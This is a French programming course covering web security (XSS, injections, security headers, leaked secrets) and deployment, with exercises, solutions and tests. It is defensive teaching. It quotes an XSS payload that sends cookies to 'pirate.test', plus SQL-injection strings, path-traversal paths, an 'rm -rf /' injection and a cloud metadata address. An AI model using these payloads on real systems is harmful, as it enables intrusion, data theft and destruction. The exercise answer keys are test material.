# 151 | Sécurité : penser comme un attaquant
Une application vulnérable n'a pas « pas eu de chance ». Des robots essaient en permanence les mêmes portes, sur tous les sites. Ferme les plus connues, et tu décourages presque tout le monde.
## Les portes les plus ouvertes
| Faille | En clair | Jour |
|---|---|---|
| contrôle d'accès | je lis l'objet d'un autre | 105, 139 |
| injection | ma saisie devient une commande | 122, 153 |
| XSS | ma saisie devient du code dans ta page | 152 |
| mauvaise configuration | clés publiques, erreurs bavardes | 154 |
| composants périmés | une bibliothèque a une faille connue | 155 |
## Trois questions pour chaque fonction
1. **Qu'est-ce qui vaut cher ici ?** Comptes, argent, messages, position.
2. **D'où viennent les données ?** Tout ce qui vient du dehors est suspect : formulaire, adresse, en-tête, fichier, autre API.
3. **Que se passe-t-il si cette protection tombe ?** Il en faut toujours une deuxième derrière.
## Le moindre privilège
Le compte de base de données de ton site n'a pas besoin de supprimer des tables. Ta clé d'envoi d'e-mails n'a pas besoin de lire les factures. Donne à chaque chose le droit minimal.
> Tout ce que tu apprends ici s'essaie sur ton projet, ou sur un site d'entraînement fait pour ça (OWASP Juice Shop, PortSwigger Academy). Nulle part ailleurs.
@points
- Lister ce qui vaut cher dans ton projet
- Repérer chaque donnée venue du dehors
- Appliquer le moindre privilège
- Réussir l'exercice de relecture
@exercice js
Écris `relire(routes)`, un petit outil de relecture. Chaque route : `{ methode, chemin, connexion, proprietaire, limite, schema }` (booléens). Rends un tableau `{ route: "POST /x", risque }`, dans l'ordre des routes, puis dans cet ordre de risques : écriture sans `connexion` → « ouvert à tous » (sauf `/connexion` et `/inscription`) ; chemin avec un paramètre (`:id`) sans `proprietaire` → « objet d'un autre » ; `/connexion`, `/inscription` ou `/mot-de-passe` sans `limite` → « essais illimités » ; écriture autre que `DELETE` sans `schema` → « données non vérifiées ».
@depart
function relire(routes) {
  return routes.filter((r) => !r.connexion);
}
@solution
const PUBLIQUES = ["/connexion", "/inscription"];
const SENSIBLES = [...PUBLIQUES, "/mot-de-passe"];
const ecrit = (r) => !["GET", "HEAD"].includes(r.methode);

const RISQUES = [
  ["ouvert à tous", (r) => ecrit(r) && !r.connexion && !PUBLIQUES.includes(r.chemin)],
  ["objet d'un autre", (r) => r.chemin.includes("/:") && !r.proprietaire],
  ["essais illimités", (r) => SENSIBLES.includes(r.chemin) && !r.limite],
  ["données non vérifiées", (r) => ecrit(r) && r.methode !== "DELETE" && !r.schema],
];

function relire(routes) {
  return routes.flatMap((r) =>
    RISQUES.filter(([, touche]) => touche(r)).map(([risque]) => ({ route: `${r.methode} ${r.chemin}`, risque })),
  );
}
@tests
const r = (methode, chemin, oui = "") => ({ methode, chemin, connexion: oui.includes("c"), proprietaire: oui.includes("p"), limite: oui.includes("l"), schema: oui.includes("s") });
const risques = (...l) => relire(l).map((x) => `${x.route} : ${x.risque}`);
test("Une route saine ne dit rien", () => egal(risques(r("GET", "/articles"), r("PATCH", "/articles/:id", "cps"), r("POST", "/connexion", "ls"), r("DELETE", "/articles/:id", "cp")), []));
test("Écrire sans être connecté", () => egal(risques(r("DELETE", "/cache")), ["DELETE /cache : ouvert à tous"]));
test("Lire l’objet d’un autre", () => egal(risques(r("GET", "/factures/:id", "c")), ["GET /factures/:id : objet d'un autre"]));
test("Une connexion sans limite ni schéma", () => egal(risques(r("POST", "/connexion")), ["POST /connexion : essais illimités", "POST /connexion : données non vérifiées"]));
test("Plusieurs risques, dans l’ordre", () => egal(risques(r("PUT", "/a/:id"), r("POST", "/mot-de-passe", "cs")), ["PUT /a/:id : ouvert à tous", "PUT /a/:id : objet d'un autre", "PUT /a/:id : données non vérifiées", "POST /mot-de-passe : essais illimités"]));

# 152 | Sécurité : le XSS
Quelqu'un écrit ceci comme nom :
```
<img src=x onerror="fetch('https://pirate.test?c=' + document.cookie)">
```
Si ta page l'insère comme du HTML, son code s'exécute chez **chaque visiteur**. Il peut lire l'écran, agir à sa place, voler un jeton.
## React te protège, sauf si tu l'enlèves
`{nom}` affiche du texte, jamais du HTML. Les trois trous restants :
| Trou | Pourquoi |
|---|---|
| `dangerouslySetInnerHTML` | insère du HTML brut |
| `href={adresse}` | `javascript:…` est une adresse |
| `element.innerHTML = …` | contourne React |
## Afficher du texte mis en forme
Convertis le Markdown en **éléments React**, ou nettoie le HTML avec une bibliothèque éprouvée (DOMPurify). N'écris pas ton propre nettoyeur de HTML : il y a des centaines de façons de le tromper.
## La deuxième barrière
```
Content-Security-Policy: default-src 'self'; script-src 'self'
```
Même si une injection passe, le navigateur refuse d'exécuter un script inconnu. Et un cookie `httpOnly` reste illisible.
> Échappe **au moment d'afficher**, pas au moment de ranger. Garde la donnée d'origine : elle ira peut-être un jour dans un e-mail ou un PDF.
@points
- Reconnaître les trois trous de React
- Refuser une adresse `javascript:`
- Expliquer le rôle de la CSP
- Réussir l'exercice du texte enrichi
@exercice react
Écris `lienSur(adresse)`, qui rend l'adresse si elle est en `http:`, `https:` ou `mailto:`, ou si elle commence par **un seul** `/`, sinon `null` (pense aux majuscules et aux espaces). Puis `Texte({ children })`, qui affiche un texte où `**gras**` devient `strong` et `[mot](adresse)` devient un lien sûr avec `rel="noreferrer"`. Un lien dangereux n'affiche que son mot. Tout HTML du texte reste du **texte**. Pas de `dangerouslySetInnerHTML`.
@depart
export function lienSur(adresse) {
  return adresse;
}

export default function Texte({ children }) {
  const html = children
    .replace(/\*\*(.+?)\*\*/g, "<strong>$1</strong>")
    .replace(/\[(.+?)\]\((.+?)\)/g, '<a href="$2">$1</a>');
  return <p dangerouslySetInnerHTML={{ __html: html }} />;
}
@solution
const PERMIS = ["http:", "https:", "mailto:"];

export function lienSur(adresse) {
  const propre = adresse.trim();
  if (/^\/(?![/\\])/.test(propre)) return propre;
  try {
    return PERMIS.includes(new URL(propre).protocol) ? propre : null;
  } catch {
    return null;
  }
}

export default function Texte({ children }) {
  const morceaux = children.split(/(\*\*.+?\*\*|\[[^\]]+\]\([^)]+\))/g);
  return (
    <p>
      {morceaux.map((m, i) => {
        const gras = m.match(/^\*\*(.+)\*\*$/);
        if (gras) return <strong key={i}>{gras[1]}</strong>;
        const lien = m.match(/^\[(.+)\]\((.+)\)$/);
        if (!lien) return m;
        const adresse = lienSur(lien[2]);
        return adresse ? <a key={i} href={adresse} rel="noreferrer">{lien[1]}</a> : lien[1];
      })}
    </p>
  );
}
@tests
const voir = async (t) => { await demonte(); await monte(<Texte>{t}</Texte>); return $("p"); };
test("Gras et lien", async () => { const p = await voir("Lis **bien** [le guide](https://exemple.cg/g)."); egal(p.textContent, "Lis bien le guide."); egal([$("strong").textContent, $("a").getAttribute("href"), $("a").rel], ["bien", "https://exemple.cg/g", "noreferrer"]); });
test("Du HTML reste du texte", async () => { const p = await voir("<img src=x onerror=alert(1)> <b>salut</b>"); egal(p.children.length, 0); ok(p.textContent.includes("<img"), "le texte a été perdu"); });
test("Même caché dans du gras ou un lien", async () => { await voir("**<img src=x>** [<i>x</i>](https://a.cg)"); ok(!$("img") && !$("i"), "du HTML a été inséré"); });
test("Un lien piégé n’est pas un lien", async () => { const p = await voir("[clique](javascript:alert)"); ok(!$("a"), "le lien existe"); egal(p.textContent, "clique"); });
test("Les adresses sûres et les autres", () => { egal(["https://a.cg", "mailto:a@b.cg", "/profil"].map(lienSur), ["https://a.cg", "mailto:a@b.cg", "/profil"]); egal(["JavaScript:alert(1)", "  javascript:alert(1)", "data:text/html,x", "//pirate.test", "/\\pirate.test", "nimporte"].map(lienSur), [null, null, null, null, null, null]); });

# 153 | Sécurité : les injections
Une injection arrive quand une **donnée** est prise pour une **commande**. C'est la même erreur partout, avec un costume différent.
```
// SQL : la saisie ' OR '1'='1 rend toutes les lignes
`SELECT * FROM membres WHERE email = '${email}'`
```
## Le remède : séparer
On envoie la commande d'un côté, les valeurs de l'autre. La base ne les mélange jamais.
```
await sql.query("SELECT * FROM membres WHERE email = $1", [email]);
```
Aucun échappement à la main, aucun guillemet à retirer. C'est la seule bonne méthode.
## Ce qu'on ne peut pas passer en paramètre
Un nom de colonne pour trier (`ORDER BY`) ne se passe pas ainsi. Utilise une **liste autorisée** :
```
const TRIS = { recent: "cree_le DESC", nom: "nom ASC" };
const tri = TRIS[req.query.tri] ?? TRIS.recent;
```
## Les autres costumes
| Où | Danger | Remède |
|---|---|---|
| fichiers | `../../.env` | résoudre, puis vérifier le dossier |
| commandes système | `; rm -rf /` | `execFile` avec un tableau |
| adresses à visiter | `http://169.254.169.254` | liste autorisée (SSRF) |
> Le nettoyage par liste **interdite** (« je retire les guillemets ») finit toujours par être contourné. Dis ce qui est permis, refuse le reste.
@points
- Reconnaître une injection dans du code
- Passer les valeurs en paramètres
- Utiliser une liste autorisée pour un tri
- Réussir l'exercice des requêtes
@exercice js
Écris `requeteMembres({ ville, mot, tri })` → `{ texte, valeurs }`, une requête PostgreSQL sur `membres`. Les filtres sont facultatifs : `ville = $n`, et `nom ILIKE $n` avec la valeur `%mot%`, où `%`, `_` et `\` du mot sont précédés de `\`. Tri autorisé : `recent` → `cree_le DESC` (défaut), `nom` → `nom ASC`. Toujours `LIMIT 50`. Puis `cheminSur(dossier, nom)` : le chemin complet si le fichier est **dans** le dossier, sinon une erreur.
@depart
function requeteMembres({ ville, mot, tri }) {
  return { texte: `SELECT id, nom FROM membres WHERE ville = '${ville}' ORDER BY ${tri}`, valeurs: [] };
}

function cheminSur(dossier, nom) {
  return `${dossier}/${nom}`;
}
@solution
const TRIS = new Map([["recent", "cree_le DESC"], ["nom", "nom ASC"]]);

function requeteMembres({ ville, mot, tri } = {}) {
  const valeurs = [];
  const place = (v) => `$${valeurs.push(v)}`;
  const filtres = [];
  if (ville) filtres.push(`ville = ${place(ville)}`);
  if (mot) filtres.push(`nom ILIKE ${place(`%${mot.replace(/[\\%_]/g, "\\$&")}%`)}`);
  const ou = filtres.length ? ` WHERE ${filtres.join(" AND ")}` : "";
  return { texte: `SELECT id, nom FROM membres${ou} ORDER BY ${TRIS.get(tri) ?? TRIS.get("recent")} LIMIT 50`, valeurs };
}

function cheminSur(dossier, nom) {
  const parties = [];
  for (const p of nom.split(/[/\\]/)) {
    if (p === "..") {
      if (parties.length === 0) throw new Error("Chemin interdit");
      parties.pop();
    } else if (p && p !== ".") parties.push(p);
  }
  if (nom.includes("\0") || /^[/\\]/.test(nom) || parties.length === 0) throw new Error("Chemin interdit");
  return `${dossier}/${parties.join("/")}`;
}
@tests
const net = (q) => ({ texte: q.texte.replace(/\s+/g, " ").trim(), valeurs: q.valeurs });
test("Sans filtre", () => egal(net(requeteMembres({})), { texte: "SELECT id, nom FROM membres ORDER BY cree_le DESC LIMIT 50", valeurs: [] }));
test("Deux filtres, deux valeurs à part", () => egal(net(requeteMembres({ ville: "Oyo", mot: "awa", tri: "nom" })), { texte: "SELECT id, nom FROM membres WHERE ville = $1 AND nom ILIKE $2 ORDER BY nom ASC LIMIT 50", valeurs: ["Oyo", "%awa%"] }));
test("Une saisie piégée reste une valeur", () => { const q = requeteMembres({ mot: "' OR 1=1 --", tri: "nom; DROP TABLE membres" }); ok(!q.texte.includes("OR 1=1") && !q.texte.includes("DROP"), q.texte); egal(q.valeurs, ["%' OR 1=1 --%"]); ok(q.texte.includes("cree_le DESC"), "tri par défaut absent"); });
test("Les jokers sont neutralisés", () => egal(requeteMembres({ mot: "100%_\\" }).valeurs, ["%100\\%\\_\\\\%"]));
test("Un tri nommé comme une propriété d’objet", () => ok(requeteMembres({ tri: "constructor" }).texte.includes("cree_le DESC"), "tri inconnu accepté"));
test("Les fichiers restent dans leur dossier", async () => { egal([cheminSur("/photos", "a.png"), cheminSur("/photos", "x/../b.png")], ["/photos/a.png", "/photos/b.png"]); for (const n of ["../.env", "x/../../.env", "/etc/passwd", "..\\..\\x", "", "."]) await leve(() => cheminSur("/photos", n), `« ${n} » accepté`); });

# 154 | Sécurité : les en-têtes et les réglages
Quelques lignes envoyées avec chaque réponse demandent au navigateur de te protéger. C'est gratuit.
| En-tête | Protège de |
|---|---|
| `Content-Security-Policy` | un script injecté |
| `Strict-Transport-Security` | un retour en `http` |
| `X-Content-Type-Options: nosniff` | un fichier pris pour un script |
| `Referrer-Policy` | des adresses privées qui fuient |
| `frame-ancestors 'none'` (dans la CSP) | ton site caché dans une autre page |
En Express, le module `helmet` pose de bonnes valeurs. Vérifie ensuite ton site sur securityheaders.com.
## Écrire une CSP
Pars du plus strict, ouvre le nécessaire :
```
default-src 'self'; script-src 'self' 'nonce-r4nd0m'; img-src 'self' https://images.exemple.cg; frame-ancestors 'none'
```
Le **nonce** est un mot tiré au hasard à chaque réponse : seul un script qui le porte s'exécute. `'unsafe-inline'` annule presque toute la protection.
Commence avec `Content-Security-Policy-Report-Only` : le navigateur signale sans bloquer.
## Les réglages oubliés
Comptes d'administration par défaut, messages d'erreur détaillés, fichiers `.git` accessibles, base ouverte à tout Internet : les robots cherchent d'abord cela.
> `Strict-Transport-Security` est retenu par le navigateur pendant des mois. Commence par une durée courte.
@points
- Poser les cinq en-têtes
- Écrire une CSP sans `'unsafe-inline'`
- Essayer en mode signalement d'abord
- Réussir l'exercice des en-têtes
@exercice node
Écris le middleware `proteger({ images })`. À **chaque** réponse : un nonce neuf (16 octets, base64) dans `res.locals.nonce` ; une CSP avec `default-src 'self'`, `script-src 'self' 'nonce-…'`, `img-src 'self'` suivi des adresses de `images`, `object-src 'none'`, `base-uri 'self'` et `frame-ancestors 'none'`, séparées par `; ` ; `X-Content-Type-Options: nosniff` ; `Referrer-Policy: strict-origin-when-cross-origin` ; et `Strict-Transport-Security: max-age=31536000; includeSubDomains`, **seulement** en `https` (`req.get("x-forwarded-proto") === "https"`).
@avant
@depart
import crypto from "node:crypto";

export const proteger = ({ images = [] } = {}) => (req, res, next) => {
  res.set("Content-Security-Policy", "script-src * 'unsafe-inline'");
  next();
};
@solution
import crypto from "node:crypto";

export const proteger = ({ images = [] } = {}) => (req, res, next) => {
  const nonce = crypto.randomBytes(16).toString("base64");
  res.locals = { ...res.locals, nonce };
  const regles = [
    ["default-src", "'self'"],
    ["script-src", "'self'", `'nonce-${nonce}'`],
    ["img-src", "'self'", ...images],
    ["object-src", "'none'"],
    ["base-uri", "'self'"],
    ["frame-ancestors", "'none'"],
  ];
  res.set("Content-Security-Policy", regles.map((r) => r.join(" ")).join("; "));
  res.set("X-Content-Type-Options", "nosniff");
  res.set("Referrer-Policy", "strict-origin-when-cross-origin");
  if (req.get("x-forwarded-proto") === "https") res.set("Strict-Transport-Security", "max-age=31536000; includeSubDomains");
  next();
};
@tests
const express = require("express"); const app = express(); app.use(proteger({ images: ["https://images.exemple.cg"] })); app.get("/", (q, r) => r.json({ nonce: r.locals.nonce }));
const va = (https) => requete(app, "GET", "/", { entetes: https ? { "X-Forwarded-Proto": "https" } : {} });
const csp = (r) => Object.fromEntries((r.entetes["content-security-policy"] ?? "").split("; ").map((d) => [d.split(" ")[0], d.split(" ").slice(1)]));
test("La CSP est stricte", async () => { const c = csp(await va()); egal([c["default-src"], c["img-src"], c["object-src"], c["base-uri"], c["frame-ancestors"]], [["'self'"], ["'self'", "https://images.exemple.cg"], ["'none'"], ["'self'"], ["'none'"]]); });
test("Le nonce est dans la CSP et dans la page", async () => { const r = await va(); ok(r.corps.nonce, "res.locals.nonce manque"); egal(csp(r)["script-src"], ["'self'", `'nonce-${r.corps.nonce}'`]); });
test("Il change à chaque réponse", async () => { const [a, b] = [await va(), await va()]; ok(a.corps.nonce !== b.corps.nonce, "nonce répété"); ok(a.corps.nonce.length >= 22, "nonce trop court"); });
test("Les autres en-têtes", async () => { const { entetes: e } = await va(); egal([e["x-content-type-options"], e["referrer-policy"]], ["nosniff", "strict-origin-when-cross-origin"]); });
test("HSTS seulement en https", async () => { egal((await va()).entetes["strict-transport-security"], undefined); ok((await va(true)).entetes["strict-transport-security"]?.includes("max-age=31536000"), "HSTS manque"); });

# 155 | Sécurité : dépendances, secrets et incident
Ton projet contient peut-être 20 fichiers à toi, et 40 000 écrits par d'autres. Ils font partie de ton application.
## Les dépendances
```
npm audit                 # failles connues
npm outdated              # versions en retard
npm ci                    # installe exactement le fichier de verrouillage
```
Avant d'ajouter un paquet : est-il maintenu ? le nom est-il **exact** ? Des pirates publient `expres` ou `reacct` en attendant une faute de frappe. Et as-tu vraiment besoin d'un paquet pour dix lignes ?
## Un secret a fui
1. **Change-le tout de suite.** Avant toute autre chose.
2. Regarde les journaux : a-t-il été utilisé ?
3. Retire-le du code. L'effacer de l'historique Git ne suffit pas : il a été copié.
4. Cherche comment c'est arrivé, et ajoute une vérification automatique.
## Un plan écrit avant l'incident
Qui prévenir, comment couper l'accès, où sont les sauvegardes. En pleine panique, on lit une liste, on n'invente pas. Si des données personnelles ont fui, la loi oblige souvent à prévenir vite l'autorité et les personnes.
> Une clé dans un dépôt public est trouvée par des robots en quelques **minutes**. Ne te dis jamais « je la retirerai demain ».
@points
- Lancer `npm audit` sur ton projet
- Connaître les quatre gestes après une fuite
- Écrire un plan d'incident d'une page
- Réussir l'exercice du détecteur
@exercice js
Écris `chercherSecrets(fichiers)`, où `fichiers` est `{ nom: texte }`. Rends `{ fichier, ligne, genre, extrait }` pour chaque secret trouvé : `sk_live_` ou `ghp_` suivi d'au moins 16 lettres ou chiffres → `"clé"` ; `-----BEGIN … PRIVATE KEY-----` → `"clé privée"` ; une adresse `protocole://nom:motdepasse@hôte` → `"adresse avec mot de passe"`. `extrait` : les 4 premiers signes du texte trouvé, puis `…`. Ignore les fichiers `.exemple` et les lignes qui contiennent `# exemple`. Les lignes commencent à 1.
@depart
function chercherSecrets(fichiers) {
  return Object.keys(fichiers)
    .filter((nom) => fichiers[nom].includes("sk_live_"))
    .map((nom) => ({ fichier: nom, ligne: 1, genre: "clé", extrait: fichiers[nom] }));
}
@solution
const GENRES = [
  ["clé", /(?:sk_live_|ghp_)[A-Za-z0-9]{16,}/g],
  ["clé privée", /-----BEGIN [A-Z ]*PRIVATE KEY-----/g],
  ["adresse avec mot de passe", /[a-z][a-z0-9+]*:\/\/[^\s:/@]+:[^\s@/]+@[^\s/]+/gi],
];

function chercherSecrets(fichiers) {
  const trouves = [];
  for (const [fichier, texte] of Object.entries(fichiers)) {
    if (fichier.endsWith(".exemple")) continue;
    texte.split("\n").forEach((contenu, i) => {
      if (contenu.includes("# exemple")) return;
      for (const [genre, motif] of GENRES) {
        for (const [vu] of contenu.matchAll(motif)) {
          trouves.push({ fichier, ligne: i + 1, genre, extrait: `${vu.slice(0, 4)}…` });
        }
      }
    });
  }
  return trouves;
}
@tests
const cle = ["sk", "live", "a1B2c3D4e5F6g7H8i9"].join("_"); const jeton = "gh" + "p_" + "a".repeat(20);
test("Une clé, avec sa ligne", () => egal(chercherSecrets({ "pay.js": `const a = 1;\nconst k = "${cle}";` }), [{ fichier: "pay.js", ligne: 2, genre: "clé", extrait: "sk_l…" }]));
test("Plusieurs sur une même ligne", () => egal(chercherSecrets({ "a.js": `${jeton} ${cle}` }).length, 2));
test("Clé privée et adresse", () => egal(chercherSecrets({ a: "-----BEGIN RSA PRIVATE KEY-----", b: "DB=postgres://awa:mangue@db.cg/x" }).map((s) => s.genre), ["clé privée", "adresse avec mot de passe"]));
test("L’extrait ne dévoile rien", () => ok(!JSON.stringify(chercherSecrets({ a: cle, b: "x://u:motdepasse@h" })).match(/a1B2|motdepasse/), "le secret est affiché"));
test("Pas de fausse alerte", () => egal(chercherSecrets({ "a.js": "process.env.STRIPE_KEY sk_live_court https://site.cg:8080/x", ".env.exemple": cle, "doc.md": `${cle} # exemple` }), []));

# 156 | Déploiement : mettre en ligne
Ton application tourne sur ton ordinateur. Pour que d'autres l'ouvrent, elle doit tourner sur une machine allumée en permanence, avec une adresse.
## Où ?
| Besoin | Exemples |
|---|---|
| site React ou Next.js | Vercel, Netlify, Cloudflare Pages |
| API Node qui reste allumée | Render, Railway, Fly.io, un VPS |
| base de données | MongoDB Atlas, Neon, Supabase |
Commence par un service qui se branche sur GitHub : tu pousses, c'est en ligne. Compare les offres gratuites **au moment où tu en as besoin** : elles changent souvent.
## Trois environnements
- **développement** : ton ordinateur, fausses données ;
- **aperçu** : une adresse par branche, pour relire ;
- **production** : les vraies personnes, les vraies données.
Chacun a **ses** clés et **sa** base. Un essai ne doit jamais toucher la production.
## Ce qui change en ligne
- le port est donné par l'hébergeur : `process.env.PORT` ;
- le disque peut s'effacer à chaque mise en ligne ;
- `NODE_ENV=production` ;
- plusieurs copies peuvent tourner : ce que tu gardes en mémoire n'est pas partagé.
> Vérifie après chaque mise en ligne : ouvre le site en navigation privée, crée un compte, fais l'action principale. Deux minutes.
@points
- Choisir un hébergeur et y relier GitHub
- Séparer les clés de chaque environnement
- Lire `PORT` et ne rien garder sur le disque
- Réussir l'exercice de préparation
@exercice terminal
`serveur.js` a deux défauts pour la mise en ligne : le port est fixe et la clé est écrite dans le code. Corrige-le (`process.env.PORT` avec 3000 par défaut, `process.env.CLE`), ajoute un script `start` qui lance `node serveur.js` dans `package.json`, écarte `.env` avec `.gitignore`, puis lance-le avec `PORT=8080 CLE=abc node serveur.js > sortie.txt`. Enregistre le tout dans Git.
@avant
{"serveur.js":"const port = 3000;\nconst cle = \"secret-du-site\";\nconsole.log(\"Port \" + port + (cle ? \", clé lue\" : \", clé absente\"));\n","package.json":"{\n  \"name\": \"api\",\n  \"scripts\": {}\n}\n",".env":"CLE=abc\n","$":"git init"}
@solution
echo 'const port = process.env.PORT ?? 3000; const cle = process.env.CLE; console.log("Port " + port + (cle ? ", clé lue" : ", clé absente"));' > serveur.js
echo '{ "name": "api", "scripts": { "start": "node serveur.js" } }' > package.json
echo ".env" > .gitignore
PORT=8080 CLE=abc node serveur.js > sortie.txt
git add .
git commit -m "Prêt pour la mise en ligne"
@tests
Le port vient de l’hébergeur :: contient serveur.js process\.env\.PORT
La clé vient des réglages :: contient serveur.js process\.env\.CLE
La clé n’est plus dans le code :: sans serveur.js secret-du-site
npm start existe :: contient package.json "start"\s*:\s*"node serveur\.js"
Il a démarré sur le port 8080 :: contient sortie.txt Port 8080, clé lue
Le secret n’est pas dans Git :: passuivi .env
Tout est enregistré :: propre

# 157 | Déploiement : une image Docker
« Ça marche chez moi. » Docker met ton application **et tout ce dont elle a besoin** dans une image. Elle tourne pareil partout.
```
FROM node:22-alpine
WORKDIR /app
COPY package*.json ./
RUN npm ci --omit=dev
COPY . .
USER node
EXPOSE 3000
CMD ["node", "serveur.js"]
```
## Pourquoi copier `package.json` d'abord ?
Docker garde chaque étape en réserve. Tant que `package.json` ne change pas, l'installation est réutilisée : 5 secondes au lieu de 2 minutes. Si tu copies tout d'abord, la moindre virgule relance l'installation.
## Quatre bonnes habitudes
- une version précise : `node:22-alpine`, pas `latest` ;
- `USER node` : si quelqu'un entre, il n'est pas administrateur ;
- un `.dockerignore` avec `node_modules`, `.git` et `.env` ;
- aucun secret dans l'image : ils restent dans ses couches.
```
docker build -t mon-api .
docker run -p 3000:3000 --env-file .env mon-api
```
## En ai-je besoin ?
Pour un site sur Vercel, non. Pour une API sur un VPS, ou une équipe avec des machines différentes, oui.
> `docker compose` lance ton API et une base ensemble avec une seule commande. Très pratique pour le développement.
@points
- Lire un Dockerfile ligne par ligne
- Expliquer l'ordre des copies
- Ne pas tourner en administrateur
- Réussir l'exercice de relecture d'image
@exercice js
Écris `relireImage(dockerfile)`, qui rend la liste des problèmes, dans cet ordre : `"version"` si `FROM` n'a pas d'étiquette ou finit par `:latest` ; `"cache"` si une ligne `COPY . .` vient **avant** la ligne `RUN npm ci` ou `RUN npm install` ; `"secret"` si une ligne `ENV` ou `ARG` porte un nom contenant `KEY`, `SECRET`, `TOKEN` ou `PASSWORD` avec une valeur ; `"administrateur"` s'il n'y a pas de `USER`, ou si le dernier est `root`. Ignore les commentaires (`#`) et la casse des mots-clés.
@depart
function relireImage(dockerfile) {
  return dockerfile.includes("latest") ? ["version"] : [];
}
@solution
function relireImage(dockerfile) {
  const lignes = dockerfile
    .split("\n")
    .map((l) => l.trim())
    .filter((l) => l && !l.startsWith("#"))
    .map((l) => {
      const [mot, ...reste] = l.split(/\s+/);
      return { mot: mot.toUpperCase(), reste: reste.join(" ") };
    });
  const place = (mot, motif) => lignes.findIndex((l) => l.mot === mot && motif.test(l.reste));
  const problemes = [];

  const image = lignes.find((l) => l.mot === "FROM")?.reste.split(" ")[0] ?? "";
  if (!/:[^/]+$/.test(image) || image.endsWith(":latest")) problemes.push("version");

  const tout = place("COPY", /^\. \.\/?$/);
  const installe = place("RUN", /^npm (ci|install)\b/);
  if (tout !== -1 && installe !== -1 && tout < installe) problemes.push("cache");

  if (place("ENV", /\w*(KEY|SECRET|TOKEN|PASSWORD)\w*[= ]\S/i) !== -1 || place("ARG", /\w*(KEY|SECRET|TOKEN|PASSWORD)\w*=\S/i) !== -1) problemes.push("secret");

  const dernier = lignes.findLast((l) => l.mot === "USER")?.reste;
  if (!dernier || dernier === "root") problemes.push("administrateur");
  return problemes;
}
@tests
const bonne = "FROM node:22-alpine\nWORKDIR /app\nCOPY package*.json ./\nRUN npm ci\nCOPY . .\nUSER node\nCMD [\"node\",\"s.js\"]";
test("Une bonne image", () => egal(relireImage(bonne), []));
test("La pire", () => egal(relireImage("from node\nCOPY . .\nRUN npm install\nENV API_KEY=abc"), ["version", "cache", "secret", "administrateur"]));
test("latest et root", () => egal(relireImage(bonne.replace("22-alpine", "latest").replace("USER node", "USER node\nUSER root")), ["version", "administrateur"]));
test("Les commentaires ne comptent pas", () => egal(relireImage(`# ENV SECRET=x\n# COPY . .\n${bonne}`), []));
test("Un ENV ordinaire est permis", () => egal(relireImage(bonne.replace("USER node", "ENV NODE_ENV=production\nARG API_KEY\nUSER node")), []));

# 158 | Déploiement : domaine, surveillance et sauvegardes
Le site est en ligne. Reste à ce qu'on le trouve, et à savoir quand il tombe.
## Un nom de domaine
Chez ton registraire, tu écris des lignes **DNS** :
| Type | Rôle | Exemple |
|---|---|---|
| `A` | nom → adresse IP | `exemple.cg → 203.0.113.7` |
| `CNAME` | nom → autre nom | `www → site.hebergeur.com` |
| `TXT` | preuve, e-mail | SPF, DKIM |
Un changement met de quelques minutes à une journée à se voir partout. L'hébergeur fournit le certificat `https` gratuitement.
## Savoir avant les autres
Trois choses à surveiller :
1. **Le site répond-il ?** Un service extérieur appelle `/sante` chaque minute.
2. **Des erreurs ?** Un outil comme Sentry les regroupe, avec la ligne de code.
3. **Est-ce lent ?** Regarde le **95e centile** : le temps que 95 % des visites ne dépassent pas. La moyenne cache les gens qui attendent.
## Les sauvegardes
La règle 3-2-1 : trois copies, deux supports, une ailleurs. Et **essaie de restaurer** une fois par mois.
> Une alerte qui sonne pour rien finit coupée. N'alerte que si quelqu'un doit agir.
@points
- Relier un nom de domaine
- Surveiller disponibilité, erreurs et lenteur
- Restaurer une sauvegarde pour de vrai
- Réussir l'exercice de la surveillance
@exercice js
Écris `centile(durees, p)` : la plus petite valeur telle qu'au moins `p` % des durées soient inférieures ou égales (`null` si vide), sans modifier le tableau. Puis `resumer(requetes)`, avec `{ statut, duree }` → `{ total, erreurs, p95 }`, où `erreurs` est le pourcentage de statuts 500 et plus, à une décimale. Enfin `creerAlerte({ seuil, prevenir })`, qui rend `mesurer(ok)` : prévient `"panne"` après `seuil` échecs **à la suite**, une seule fois, puis `"retour"` au premier succès qui suit.
@depart
function centile(durees, p) {
  return durees.sort()[Math.floor(durees.length * p / 100)];
}

function resumer(requetes) {
  return { total: requetes.length, erreurs: 0, p95: 0 };
}

function creerAlerte({ seuil, prevenir }) {
  return (ok) => { if (!ok) prevenir("panne"); };
}
@solution
function centile(durees, p) {
  if (durees.length === 0) return null;
  const triees = durees.toSorted((a, b) => a - b);
  return triees[Math.max(0, Math.ceil((triees.length * p) / 100) - 1)];
}

function resumer(requetes) {
  const rates = requetes.filter((r) => r.statut >= 500).length;
  return {
    total: requetes.length,
    erreurs: requetes.length ? Math.round((rates * 1000) / requetes.length) / 10 : 0,
    p95: centile(requetes.map((r) => r.duree), 95),
  };
}

function creerAlerte({ seuil, prevenir }) {
  let echecs = 0;
  let enPanne = false;
  return (ok) => {
    if (ok) {
      if (enPanne) prevenir("retour");
      echecs = 0;
      enPanne = false;
      return;
    }
    echecs += 1;
    if (echecs >= seuil && !enPanne) {
      enPanne = true;
      prevenir("panne");
    }
  };
}
@tests
test("Les centiles", () => { const cent = Array.from({ length: 100 }, (_, i) => 100 - i); egal([centile(cent, 95), centile(cent, 50), centile(cent, 100), centile([7], 95)], [95, 50, 100, 7]); egal(cent[0], 100, "le tableau a été trié"); });
test("Les nombres se trient comme des nombres", () => egal(centile([5, 1000, 9, 80], 50), 9));
test("Rien à mesurer", () => egal(resumer([]), { total: 0, erreurs: 0, p95: null }));
test("Le résumé", () => egal(resumer([{ statut: 200, duree: 10 }, { statut: 404, duree: 20 }, { statut: 503, duree: 900 }]), { total: 3, erreurs: 33.3, p95: 900 }));
test("Une alerte après trois échecs, une seule fois", () => { const dits = []; const m = creerAlerte({ seuil: 3, prevenir: (x) => dits.push(x) }); [false, false, true, false, false, false, false, false, true, true].forEach((x) => m(x)); egal(dits, ["panne", "retour"]); });

# 159 | CI/CD : vérifier à chaque envoi
« J'ai oublié de lancer les tests. » Tout le monde l'a dit. L'**intégration continue** les lance à ta place, à chaque envoi, sur une machine propre.
```
# .github/workflows/verifier.yml
name: Vérifier
on: [push, pull_request]
jobs:
  tests:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: 22, cache: npm }
      - run: npm ci
      - run: npm run lint
      - run: npm test
      - run: npm run build
```
En YAML, les espaces au début des lignes comptent : deux par niveau, jamais de tabulation.
## Le bon ordre
